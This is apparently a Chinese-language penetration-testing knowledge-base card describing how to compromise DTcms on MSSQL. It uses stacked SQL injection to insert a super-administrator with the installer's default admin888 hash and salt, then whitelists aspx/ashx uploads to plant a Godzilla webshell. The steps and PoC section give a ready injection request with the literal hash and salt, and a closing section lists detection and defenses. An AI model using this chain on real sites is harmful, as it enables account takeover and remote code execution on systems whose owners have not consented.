---
id: web-generic-sqli-dtcms-stacked-insert-admin-installer-hash-upload-getshell
title: DTcms MSSQL 堆叠注入插入管理员：复用安装 SQL 中 admin888 的哈希与 salt，登录后台改上传类型传哥斯拉马
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-stacked-insert-cms-admin-reuse-installer-hash
aliases:
- DTcms 堆叠注入加管理员
- admin888 哈希复用
- dt_manager insert
- 堆叠注入伪造超管
- DTcms 上传类型 getshell
- 哥斯拉 aspx ashx
tags:
- sqli
- mssql
- stacked-query
- dtcms
- admin-takeover
- password-hash
- upload
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V821
  verified_at: '2026-11-15T15:51:18+08:00'
  notes: 已对照全文与9张图核对：报错泄露DTcms命名空间与管理员哈希、堆叠insert dt_manager(role_id,role_type,father_id,user_name,password,salt,is_lock) values(1,1,0,'test','87FA6AD6CBFDF3108E4DD6F47F5D04A4','24V0XZ',0)、test/admin888登录超管、后台加aspx/ashx传哥斯拉马均与原文一致。修正一处：原文erui账号salt与安装SQL默认行同为24V0XZ，删去「盐值各不相同」的不实表述，改为密文不可逆+默认哈希对公开。dedup对比IF续接卡与MySQL堆叠卡为不同链，判新增成立；dup-scan未涉及。原文未给受影响区间（后台V4.0.3为目标环境），未设affected_versions正确。未复现。
---

## 一句话结论

MSSQL 注入点支持堆叠多语句、且数据库账号对管理员表有写权限时，不必破解库里的加盐哈希：从 CMS 源码的安装 SQL 中取出默认管理员（admin888）的「哈希 + salt」配对，用 `;insert into dt_manager(...) values(...)` 原样插入一条新管理员，即可用公开默认口令登录超管后台，再在后台把 aspx/ashx 加入上传白名单、上传哥斯拉马完成 getshell。

## 原理

- 加盐哈希本身不可逆，但 CMS 安装脚本为了让默认管理员（admin，明文 admin888）开箱可用，通常把「password 密文 + 对应 salt」这对值硬编码在 `.sql` 安装文件里。这对值是自洽的：登录时服务端读出该行的 salt，对用户输入的口令做同样的加盐/加密运算再比较，因此原样复制这对值插入新行，输入 admin888 就会通过校验。
- 权限由 `role_id`/`role_type` 等字段决定，插入时填超级管理员对应的值（本例 role_id=1、role_type=1）即获得后台最高权限；`is_lock=0` 保证账号可登录。
- 与"破解口令"相比，这条路径绕开了哈希强度：目标库里现有账号的密文不可逆（拿去 MD5 破解网站也解不出），但安装默认行的「哈希 + salt」公开已知，原样复制即可。
- 进入后台后，DTcms 的上传类型是后台可配置项；把 `aspx`/`ashx` 加入允许列表后，上传目录位于 IIS 可解析路径，哥斯拉的 aspx/ashx 马落地即被当代码执行，形成从注入到命令执行的完整链。

## 触发条件

- 后端为 Microsoft SQL Server，注入点支持堆叠查询（分号不被过滤、驱动允许多语句），或可用 MSSQL `IF` 等无分号续接方式执行 DML。
- 数据库账号对管理员表（本例 `dt_manager`）有 INSERT 权限。
- 目标为 DTcms 或密码方案相同的 CMS，且源码/安装 SQL 可获取（GitHub、安装包、源码泄露）。
- 后台存在可编辑的上传类型/扩展名白名单，且上传目录可被 Web 服务器解析执行。

## 利用步骤

1. 通过报错或页面特征确认目标是 DTcms + MSSQL（堆栈里出现 DTcms.BLL/DTcms.Data 等命名空间）。
2. 从源码仓库或安装包中找到 `DtcmsDb.sql`，全局搜索 `salt`/`dt_manager`，取默认管理员行的 password 与 salt（admin888 对应的固定哈希对）。
3. 确认堆叠可用：在注入参数后追加 `;select 1--` 或 `;waitfor delay '0:0:3'--` 观察是否执行。
4. 构造插入语句，只填必要列（role_id、role_type、father_id、user_name、password、salt、is_lock），把默认行的 password/salt 原样复制，用户名换成自己的（如 test）。
5. 用 `test/admin888` 登录后台，确认角色为超级管理员。
6. 后台找到上传类型/附件扩展名设置，添加 `aspx`、`ashx`；上传哥斯拉对应格式的 webshell，用哥斯拉客户端连接，文件管理/命令执行验证。

## PoC

```http
# 注入参数（示例）
GET /xxx?id=1;insert into dt_manager(role_id,role_type,father_id,user_name,password,salt,is_lock) values(1,1,0,'test','87FA6AD6CBFDF3108E4DD6F47F5D04A4','24V0XZ',0);-- + HTTP/1.1
Host: target
```

```sql
-- 源码安装 SQL 中的默认管理员行（哈希与 salt 为公开默认值，示意）
INSERT [dbo].[dt_manager] ([role_id],[role_type],[user_name],[password],[salt],[is_lock])
VALUES (1, 1, N'admin', N'<默认 admin888 对应哈希>', N'<对应 salt>', 0)
```

- 实测登录 `test/admin888` 成功且为超级管理员；后台添加 aspx/ashx 上传类型后上传哥斯拉马，客户端可连接并执行命令。

## 变体与关联

- 若堆叠被拦截但 SQL Server 允许语句续接，可用 `if(1=1) insert ...` 形式（见 [[web-generic-sqli-mssql-if-conditional-insert-update-admin]]）。
- 若已知某现有管理员的 salt 与目标哈希算法，也可直接 `update` 该行 password 为已知口令的密文；若安装默认行的 salt 不可用，则退回寻找其他可伪造哈希的入口。
- 通用分号堆叠语句续接见 [[web-generic-sqli-stacked-query-statement-chaining]]；进入后台后的其他 getshell 方式见 [[web-generic-sqli-mssql-backup-sp-makewebtask-webshell]]。
- 变体：其他 CMS 的安装 SQL 同样常含默认管理员哈希对；审计时优先全局搜索 `insert` + `salt`。
- 边界：数据库账号只读、管理员表被触发器/约束限制、安装 SQL 被删除或默认行被改过时失效。

## 检测与防御

- 检测：注入参数中出现 `;insert into`、`dt_manager`、`update ... set password` 等关键字；随后出现新管理员账号的登录；后台修改上传类型/扩展名白名单的操作日志。
- 检测：同一来源在注入请求后短时间内访问后台登录页并成功登录（新账号首次登录）。
- 防御：参数化查询杜绝拼接；Web 数据库账号最小权限，禁止对账号表写；安装后删除/重置默认管理员及其哈希；上传类型白名单服务端硬编码、不可由后台修改；上传目录禁止脚本执行（IIS 处理程序映射移除或独立域）。
